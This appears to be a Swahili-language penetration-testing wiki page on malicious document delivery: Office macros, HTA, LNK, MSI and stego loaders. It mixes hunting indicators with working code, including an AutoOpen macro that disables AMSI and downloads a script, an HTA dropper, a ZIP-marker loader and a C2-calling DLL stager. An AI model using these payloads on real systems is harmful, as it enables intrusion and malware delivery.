# <span class="translation-source-anchor" id="phishing-files--documents"></span>Faili na Hati za Hadaa

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Hati za Office

Microsoft Word hukagua uhalali wa data ya faili kabla ya kuifungua. Uhakiki wa data hufanywa kwa kutambua muundo wa data kwa kuulinganisha na kiwango cha OfficeOpenXML. Ikiwa kosa lolote litatokea wakati wa utambuzi wa muundo wa data, faili inayochanganuliwa haitafunguliwa.

Kwa kawaida, faili za Word zenye makro hutumia kiendelezi cha `.docm`. Hata hivyo, inawezekana kubadilisha jina la faili kwa kubadilisha kiendelezi chake na bado kuhifadhi uwezo wake wa kutekeleza makro.\
Kwa mfano, faili ya RTF haiwezi kutumia makro kiasili, lakini faili ya DOCM ikibadilishwa jina kuwa RTF itashughulikiwa na Microsoft Word na itaweza kutekeleza makro.\
Mifumo na taratibu zilezile za ndani zinatumika kwa programu zote za Microsoft Office Suite (Excel, PowerPoint n.k.).

Unaweza kutumia amri ifuatayo kuangalia ni viendelezi vipi vitakavyotekelezwa na baadhi ya programu za Office:

```bash
assoc | findstr /i "word excel powerp"
```

Faili za DOCX zinazorejelea kiolezo cha mbali (Faili –Chaguo –Viongezi –Dhibiti: Violezo –Nenda) kilicho na makro zinaweza pia “kutekeleza” makro.

### <span class="translation-source-anchor" id="external-image-load"></span>Upakiaji wa Picha za Nje

Nenda kwenye: _Ingiza --> Vipengee vya Haraka --> Sehemu_\
_**Vikundi**: Viungo na Marejeleo, **Majina ya sehemu**: includePicture, na **Jina la faili au URL**:_ http://<ip>/whatever

![Hati za Office - Upakiaji wa Picha za Nje: Nenda kwenye: Ingiza -- Vipengee vya Haraka -- Sehemu](<../../images/image (155).png>)

Kwa maelezo kuhusu kuchanganua hati iliyopokelewa badala ya kuunda moja, angalia [Uchambuzi wa makro ya VBA: msimbo taka na UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Mlango wa Nyuma wa Makro

Inawezekana kutumia makro kuendesha msimbo wowote kutoka kwenye hati.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Vitendaji vya kupakia kiotomatiki

Kadiri vinavyotumiwa sana, ndivyo uwezekano wa AV kuvitambua unavyoongezeka.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Mifano ya Msimbo wa Makro

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` yenye vipande vya payload katika seli

Macro ya `.xlsm` inaweza kuhifadhi programu inayotekelezeka iliyosimbwa katika seli za laha ya kazi badala ya katika chanzo cha VBA. Katika mfano ulioripotiwa, `Workbook_Open` huita utaratibu unaounganisha Base64 kutoka `Sheets("Sheet 1").Range("D11")` kwenda chini hadi seli tupu, huisimbua, huiandika katika `%ProgramData%`, na kuiwasha. Macro lazima iwezeshwe au iruhusiwe kujiendesha kiotomatiki; dondoo linaonyesha tu uundaji upya kutoka seli, si visaidizi vya kusimbua na kuandika faili.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Utaratibu ulioripotiwa huandika na kuzindua faili tu wakati `Dir(payload) = ""`. Ikiwa njia hiyo tayari ipo, huruka hatua zote mbili kwenye ufunguzi unaofuata.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Ondoa metadata wewe mwenyewe

Nenda kwenye **Faili > Maelezo > Kagua Hati > Kagua Hati**, hatua hiyo itafungua Kikaguzi cha Hati. Bofya **Kagua** kisha **Ondoa Zote** karibu na **Sifa za Hati na Taarifa za Kibinafsi**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Kiendelezi cha DOC

Ukimaliza, chagua menyu kunjuzi ya **Hifadhi kama aina** , badilisha umbizo kutoka **`.docx`** hadi **Word 97-2003 `.doc`**.\
Fanya hivi kwa sababu **huwezi kuhifadhi makro ndani ya `.docx`** na kuna **unyanyapaa** **kuhusu** kiendelezi cha makro kinachowezeshwa **`.docm`** (kwa mfano, ikoni ya kijipicha ina alama kubwa ya `!` na baadhi ya lango za wavuti/barua pepe huzizuia kabisa). Kwa hivyo, kiendelezi hiki cha **zamani cha `.doc` ndicho suluhisho bora la kati**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Vijenereta vya makro hasidi

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Kijenereta cha Makro cha Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Makro za LibreOffice ODT zinazojiendesha (Basic)

Hati za LibreOffice Writer zinaweza kupachika makro za Basic na kuzitekeleza kiotomatiki faili inapofunguliwa kwa kuhusisha makro na tukio la **Open Document** (Tools → Customize → Events → Open Document → Macro…).<sup>[[1]](#references)</sup> Makro rahisi ya reverse shell inaonekana hivi:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Kumbuka alama za nukuu zilizorudiwa (`""`) ndani ya mfuatano wa herufi – LibreOffice Basic huzitumia kuwakilisha alama halisi za nukuu, kwa hivyo mizigo inayomalizia kwa `...==""")` huweka amri ya ndani na hoja ya Shell zikiwa na mabano yanayolingana.

Vidokezo vya uwasilishaji:

- Hifadhi kama `.odt` na uhusishe makro na tukio la hati ili litekelezwe mara tu hati inapofunguliwa.
- Unapotuma barua pepe kwa kutumia `swaks`, tumia `--attach @resume.odt` (inahitajika `@` ili baiti za faili, badala ya mfuatano wa jina la faili, zitumwe kama kiambatisho). Hili ni muhimu sana unapotumia vibaya seva za SMTP zinazokubali wapokeaji wowote wa `RCPT TO` bila uthibitishaji.

## <span class="translation-source-anchor" id="hta-files"></span>Faili za HTA

HTA ni programu ya Windows ambayo **huunganisha HTML na lugha za uandishi (kama vile VBScript na JScript)**. Hutengeneza kiolesura cha mtumiaji na kutekelezwa kama programu "inayoaminika kikamilifu", bila vikwazo vya modeli ya usalama ya kivinjari.

HTA hutekelezwa kwa kutumia **`mshta.exe`**, ambayo kwa kawaida **husakinishwa** pamoja na **Internet Explorer**, hivyo **`mshta` hutegemea IE**. Kwa hivyo, ikiwa imeondolewa, HTA hazitaweza kutekelezwa.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Kadi bandia za viambatisho kwenye barua pepe za HTML

Barua pepe ya HTML inaweza kuiga kadi ya asili ya mtoa huduma ya kuhakiki kiambatisho badala ya kuwa na kiambatisho halisi. Talos iliona kadi ya Gmail iliyoundwa upya kutoka sehemu nne za MIME za PNG zilizopachikwa na kusimbwa kwa Base64. Kiolesura kizima cha kuona kilifungwa ndani ya kiungo kimoja, na thamani ya mpokeaji katika `?m=<target-id>` iliwezesha ufuatiliaji kwa kila mpokeaji. Kiungo kilianza kwa `//` badala ya `http://` au `https://`; vivinjari hutatua umbo hilo linalohusiana na itifaki, lakini vichimbaji vya URL vinavyotambua URL zilizoainishwa kikamilifu pekee vinaweza kukikosa.<sup>[[11]](#references)</sup>

Wakati wa uchanganuzi, kagua MIME ghafi badala ya kuamini orodha ya viambatisho inavyoonyeshwa. Jenga upya jinsi sehemu za picha zilizopachikwa zinavyounda kadi inayoonekana, tambua kiungo kilichoifunga, na urekebishe thamani za `href` zinazohusiana na itifaki kabla ya kutoa URL.<sup>[[11]](#references)</sup>

Kwa majaribio ya kughushi mtumaji wa bahasha/kichwa na ya ulinganifu wa DMARC, angalia [Hatua za kukabiliana na kughushi barua pepe za SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Kulazimisha Uthibitishaji wa NTLM

Kuna njia kadhaa za **kulazimisha uthibitishaji wa NTLM “ukiwa mbali”**; kwa mfano, unaweza kuongeza **picha zisizoonekana** kwenye barua pepe au HTML ambayo mtumiaji atafikia (hata MitM ya HTTP?). Au mtumie mwathiriwa **anwani ya faili** zitakazoweza **kuanzisha** **uthibitishaji** kwa **kufungua folda tu.**

**Angalia mawazo haya na mengine kwenye kurasa zifuatazo:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Uelekezaji upya wa NTLM

Usisahau kwamba unaweza si tu kuiba heshi au uthibitishaji, bali pia **kufanya mashambulizi ya uelekezaji upya wa NTLM**:

- [**Mashambulizi ya uelekezaji upya wa NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (uelekezaji upya wa NTLM kwenye vyeti)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Njia ya mkato ya LNK kwenda `ftp.exe` kwa ajili ya kupanga amri za ndani

Njia ya mkato inaweza kuanzisha `ftp.exe -s:icon.ico` ikiwa na faili ya amri za maandishi iliyofichwa kwa kiendelezi cha picha.<sup>[[12]](#references)</sup> Chaguo la `-s:` husoma amri za FTP za ndani; kwenye Windows 8 na matoleo ya baadaye, faili hiyo lazima iwe na usimbaji wa UTF-8.<sup>[[13]](#references)</sup> Mstari unaoanza na `!` huendesha amri ya ndani kupitia `cmd /c`, bila kutuma amri hiyo kwa seva ya FTP. Muunganisho wa FTP hauhitajiki kwa njia hii ya utekelezaji wa ndani.<sup>[[14]](#references)</sup> Katika mlolongo ulioripotiwa, hati ya FTP ilifikia faili ya pili ya amri. Mstari mzima wa `!` ndio muhimu: `!more res.ico` pekee huonyesha faili, ilhali kuelekeza matokeo kupitia `cmd` hutekeleza yaliyomo.<sup>[[12]](#references)[[14]](#references)</sup>

Mlolongo huohuo ulitumia kazi inayojirudia ili kusoma upya faili ya amri inayoweza kuandikwa, badala ya kusakinisha programu mpya inayotekelezeka kwa kila sasisho. Kitendo cha kazi kilikuwa `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; faili hiyo ilikuwa na amri iliyochukua maagizo ilipoendeshwa. Toleo lingine linalohusiana lilipakua faili mbadala ya amri kabla ya muda ulioratibiwa wa kuendesha. Faili lazima iwepo na iweze kusomwa kazi inapoanza; `conhost` haiinui ruhusa za kazi zaidi ya tokeni ya mtumiaji iliyosanidiwa.<sup>[[12]](#references)</sup> Tazama [utekelezaji wa kazi zilizoratibiwa](../../windows-hardening/lateral-movement/atexec.md) kwa maelezo ya jinsi kazi zinavyofanya kazi.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Njia ya mkato ya VHDX yenye MSI iliyofichwa na hati ya chambo

VHDX iliyowekwa inaweza kuonyesha LNK inayoonekana huku ikificha MSI na lahajedwali la chambo katika hifadhi hiyo hiyo. Katika mlolongo ulioripotiwa, LNK ilitumia `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Kitenganishi cha `&` hufungua hati ya chambo hata kama amri ya kisakinishi itashindwa; kufunguka kwa hati si uthibitisho kwamba usakinishaji umefaulu. Huu ni utofauti wa uwasilishaji wa [utekelezaji wa kitendo maalum cha MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), wala si ongezeko la ruhusa za MSI lenyewe.<sup>[[12]](#references)</sup>

Kwa MSI hii, `CustomAction.Type` **194** huunganisha EXE iliyohifadhiwa kwenye jedwali la `Binary` (**2**) na alama za kupuuza msimbo wa kurudi (**64**) na utekelezaji wa wakati mmoja (**128**). Mchanganyiko wa **64 + 128** unamaanisha Windows Installer haisubiri EXE imalize; alama ya 128 pekee ingesubiri hadi mwisho wa mfuatano.<sup>[[15]](#references)[[16]](#references)</sup> Kagua `Source` ya kitendo ukilinganisha na jedwali la `Binary` na mahali pake katika `InstallExecuteSequence` kabla ya kuhusisha utekelezaji na EXE hiyo iliyopachikwa.<sup>[[12]](#references)[[15]](#references)</sup> [Njia ya UNC ya WebDAV inaweza kuwasilisha MSI ya mbali](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), lakini hiyo ni njia tofauti ya kuanzisha.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Vipakiaji vya LNK + Mizigo inayopachikwa ndani ya ZIP (msururu usio na faili)

Kampeni zenye ufanisi mkubwa hutuma faili ya ZIP iliyo na nyaraka mbili halali za chambo (PDF/DOCX) na faili hasidi ya .lnk. Mbinu ni kwamba kipakiaji halisi cha PowerShell huhifadhiwa ndani ya baiti ghafi za ZIP baada ya alama ya kipekee, na .lnk huitoa na kuiendesha yote kwenye kumbukumbu.<sup>[[2]](#references)</sup>

Mtiririko wa kawaida unaotekelezwa na amri fupi ya mstari mmoja ya PowerShell kwenye .lnk:

1) Tafuta ZIP ya awali katika njia za kawaida: Eneo-kazi, Vipakuliwa, Hati, %TEMP%, %ProgramData%, na folda mama ya saraka ya sasa ya kufanya kazi.
2) Soma baiti za ZIP na utafute alama iliyowekwa moja kwa moja kwenye msimbo (kwa mfano, xFIQCV). Kila kitu baada ya alama hiyo ndicho kishikizo cha PowerShell kilichopachikwa.
3) Nakili ZIP hadi %ProgramData%, itoe hapo, kisha ufungue faili ya chambo ya .docx ili ionekane halali.
4) Bypassi AMSI kwa mchakato wa sasa: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Ondoa ufichaji wa hatua inayofuata (kwa mfano, ondoa herufi zote za #) na uitekeleze kwenye kumbukumbu.

Mfano wa muundo wa msingi wa PowerShell wa kutoa na kuendesha hatua iliyopachikwa:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Vidokezo
- Mara nyingi usambazaji hutumia vibaya vikoa vidogo vya PaaS vinavyoaminika (kwa mfano, *.herokuapp.com), na huenda vikadhibiti ufikishaji wa mizigo (kwa mfano, kutoa ZIP zisizo na madhara kulingana na IP/UA).
- Hatua inayofuata mara nyingi hufungua usimbaji wa shellcode ya base64/XOR na kuiendesha kupitia Reflection.Emit + VirtualAlloc ili kupunguza mabaki kwenye diski.

Uendelevu uliotumika katika msururu huo huo
- Utekaji wa COM TypeLib wa kidhibiti cha Microsoft Web Browser ili IE/Explorer au programu yoyote inayokipachika ianzishe upya mzigo kiotomatiki.<sup>[[2]](#references)[[4]](#references)</sup> Tazama maelezo na amri zilizo tayari kutumika hapa:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Faili za ZIP zilizo na mfuatano wa alama wa ASCII (kwa mfano, xFIQCV) ulioongezwa mwishoni mwa data ya kumbukumbu.
- .lnk inayochunguza folda za mzazi/za mtumiaji ili kupata ZIP na kufungua hati ya chambo.
- Kuchezea AMSI kupitia `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Mazungumzo marefu ya kibiashara yanayohitimishwa kwa viungo vilivyopangishwa chini ya vikoa vya PaaS vinavyoaminika.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Uwekaji wa hatua kwa kutumia LNK inayoanza na chambo → uendelevu kupitia kazi iliyoratibiwa → upakiaji wa pembeni wa CPL inayoaminika

Mchoro mwingine unaojirudia ni **.lnk `.lnk`inayojifanya kuwa hati** inayofungua mara moja chambo kisicho na madhara huku ikiweka msururu halisi chinichini.<sup>[[3]](#references)</sup>

Mtiririko wa kazi ulioonekana:
1. Njia ya mkato **hujifanya kuwa PDF** na hutumia `conhost.exe` au proksi inayofanana kuzindua kipakuaji cha PowerShell kilichofichwa.
2. PowerShell hugawanya tokeni zilizo wazi (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`) ili ugunduzi rahisi unaotafuta `iwr`, `gci`, `ren`, `cpi`, au `schtasks` usilione agizo hilo.
3. Kipangaji hupakua **hati ya chambo kwanza**, huifungua kwa mwathiriwa, kisha huunda upya faili hasidi chinichini.
4. Mizigo vinaweza kuandikwa kwa **viendelezi bandia** na kisha kubadilishwa majina kwa kuondoa herufi za kujaza, hivyo kuchelewesha kuonekana kwa faili dhahiri za `.exe` / `.cpl`.
5. Uendelevu huwekwa kwa **kazi iliyoratibiwa ya kila dakika** inayoanzisha programu pangishi inayoaminika kutoka kwenye njia inayoweza kuandikwa na mtumiaji.

Vidokezo vichache vya kutafuta kutokana na muundo huu:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Muundo muhimu wa uwekaji wa faili za awali wa kutambua ni:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` au `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Kwa nini hatua ya pili ni fiche

Katika uchunguzi kifani wa Rapid7, kazi iliyoratibiwa ilizindua mara kwa mara **`Fondue.exe`** kutoka `C:\Users\Public\`. Kwa sababu **`APPWIZ.cpl`** iliwekwa kando yake na kusafirisha **`RunFODW`**, programu pangishi ya Microsoft inayoaminika ilipakia CPL ya mshambulizi badala ya nakala halali ya mfumo.

Kisha CPL hufanya yafuatayo:
- Husoma kipande cha data cha **AES-256-CBC** kutoka `C:\Windows\Tasks\editor.dat`
- Hukisimbua kupitia **Windows CNG / `bcrypt.dll`**
- Hutenga kumbukumbu inayoweza kutekelezeka na kunakili shellcode iliyosimbuliwa
- Huitekeleza kwa njia isiyo ya moja kwa moja kwa kupitisha kielekezi cha shellcode kama callback ya **`EnumUILanguagesW`**

Hatua hiyo ya mwisho inafaa kutafutiwa kando: programu hasidi mara nyingi huepuka kuruka moja kwa moja kwa `((void(*)())buf)()` na badala yake hutumia vibaya **WinAPI halali inayopokea callback** kuhamisha utekelezaji.

Payload iliyosimbuliwa katika kampeni hii ilikuwa shellcode ya **Donut** , ambayo kisha ilipanga PE ya mwisho kikamilifu kwenye kumbukumbu na kurekebisha **AMSI/WLDP/ETW** katika mchakato wa sasa kabla ya kukabidhi utekelezaji. Kwa maelezo zaidi kuhusu upakiaji wa pembeni na uchakataji wa baada ya utekelezaji ulio kwenye kumbukumbu, tazama:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Njia za vitendo za kuanza uchunguzi:
- `.lnk` ikizindua `powershell.exe` au `conhost.exe`, ikifuatiwa na hati ya udanganyifu inayoonekana.
- Vipakuliwa vya muda mfupi kwenda **`C:\Users\Public\`** vikifuatiwa na kubadilishwa majina mara moja kutoka viendelezi visivyo na maana.
- Kazi zilizoratibiwa zenye majina ya kawaida kama `GoogleErrorReport` zinazoendeshwa kutoka **saraka zinazoweza kuandikwa na mtumiaji**.
- Programu zinazoaminika zinazopakia faili za **`.cpl` / `.dll`** kutoka saraka ileile isiyo ya mfumo.
- Vipande vya maandishi vya Base64 vilivyoandikwa chini ya **`C:\Windows\Tasks\`** na kisha kusomwa na moduli iliyopakiwa pembeni.

Kwa upakiaji wa moja kwa moja wa applet ya mbali badala ya kuweka CPL kando ndani ya kifaa, angalia [Applet za Paneli Dhibiti kupitia WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Payload zilizofichwa kwa steganografia ndani ya picha na kutenganishwa kwa alama (PowerShell stager)

Minyororo ya hivi karibuni ya vipakiaji huwasilisha JavaScript/VBS iliyofichwa ambayo husimbua na kuendesha PowerShell stager ya Base64. Stager hiyo hupakua picha (mara nyingi GIF) iliyo na DLL ya .NET iliyosimbwa kwa Base64 na kufichwa kama maandishi ya kawaida kati ya alama za kipekee za mwanzo/mwisho. Hati hutafuta vitenganishi hivi (mifano iliyoonekana: «<<sudo_png>> … <<sudo_odt>>>»), huchopoa maandishi yaliyo katikati, huyasimbua kutoka Base64 hadi baiti, hupakia mkusanyiko kwenye kumbukumbu na kuita mbinu inayojulikana ya kuingilia kwa kutumia URL ya C2.<sup>[[5]](#references)</sup>

Mtiririko wa kazi
- Hatua ya 1: Kitelekezaji cha JS/VBS kilichowekwa kwenye kumbukumbu ya faili → hufungua Base64 iliyopachikwa → huzindua kiandaaji cha PowerShell kwa -nop -w hidden -ep bypass.
- Hatua ya 2: Kiandaaji cha PowerShell → hupakua picha, huchopoa Base64 iliyowekewa alama za mipaka, hupakia DLL ya .NET kwenye kumbukumbu na kuita mbinu yake (kwa mfano, VAI) ikipitisha URL ya C2 na chaguo.
- Hatua ya 3: Kipakiaji hurejesha mzigo wa mwisho na kwa kawaida huuingiza kupitia ubandikaji wa mchakato ndani ya programu ya mfumo inayoaminika (mara nyingi MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Tazama maelezo zaidi kuhusu ubandikaji wa mchakato na utekelezaji wa proksi kupitia zana za mfumo zinazoaminika hapa:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Mfano wa PowerShell wa kuchopoa DLL kutoka kwenye picha na kuita mbinu ya .NET ndani ya kumbukumbu:

<details>
<summary>Kichopoa na kipakiaji cha mzigo wa steganografia wa PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Vidokezo
- Hii ni ATT&CK T1027.003 (steganografia/ufichaji wa alama).<sup>[[6]](#references)</sup> Alama hutofautiana kati ya kampeni.
- Ukwepaji wa AMSI/ETW na ufichuaji wa misimbo ya nyuzi hutumika kwa kawaida kabla ya kupakia mkusanyiko.
- Uwindaji: changanua picha zilizopakuliwa kutafuta vitenganishi vinavyojulikana; tambua PowerShell inayofikia picha na kusimbua mara moja vifurushi vya Base64.

Tazama pia zana za steganografia na mbinu za kuchopoa:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Vitelekezaji vya JS/VBS → uwekaji wa hatua ya PowerShell kupitia Base64

Hatua ya mwanzo inayojirudia ni faili ndogo ya `.js` au `.vbs` iliyofichwa kwa kiwango kikubwa, inayowasilishwa ndani ya kumbukumbu ya faili. Lengo lake pekee ni kusimbua mfuatano wa Base64 uliopachikwa na kuzindua PowerShell kwa `-nop -w hidden -ep bypass` ili kuanzisha hatua inayofuata kupitia HTTPS.<sup>[[5]](#references)</sup>

Mantiki ya kielelezo (ya kufikirika):
- Soma yaliyomo kwenye faili lenyewe
- Tafuta blobu ya Base64 kati ya mifuatano ya upotoshaji
- Simbua hadi maandishi ya PowerShell ya ASCII
- Tekeleza kwa kutumia `wscript.exe`/`cscript.exe` kuita `powershell.exe`

Viashiria vya uwindaji
- Viambatisho vya JS/VBS vilivyohifadhiwa kwenye kumbukumbu vikizindua `powershell.exe` na `-enc`/`FromBase64String` kwenye mstari wa amri.
- `wscript.exe` ikizindua `powershell.exe -nop -w hidden` kutoka kwenye njia za muda za mtumiaji.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Hati za MSC kama vyombo vya utekelezaji (GrimResource)

Faili za Microsoft Management Console (`.msc`) ni ufafanuzi wa konsoli wa XML ambao kwa kawaida hufunguliwa na `mmc.exe`. **GrimResource** hutumia kwa nia ovu rejeleo la `StringTable` kwa rasilimali ya `apds.dll` iliyo na mbinu ya zamani ya XSS, hivyo mtumiaji anapofungua konsoli iliyoundwa mahsusi, JavaScript huendeshwa ndani ya `mmc.exe`. Sampuli zilizochunguzwa zilichanganya ufichaji unaotumia `transformNode` na **DotNetToJScript** ili kuanzisha payload ya .NET bila kutumia njia ya kawaida ya makro za Office.<sup>[[9]](#references)</sup>

Kwa uchunguzi wa awali tuli, ichukulie MSC isiyoaminika kama maandishi na **usiibofye mara mbili** :<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

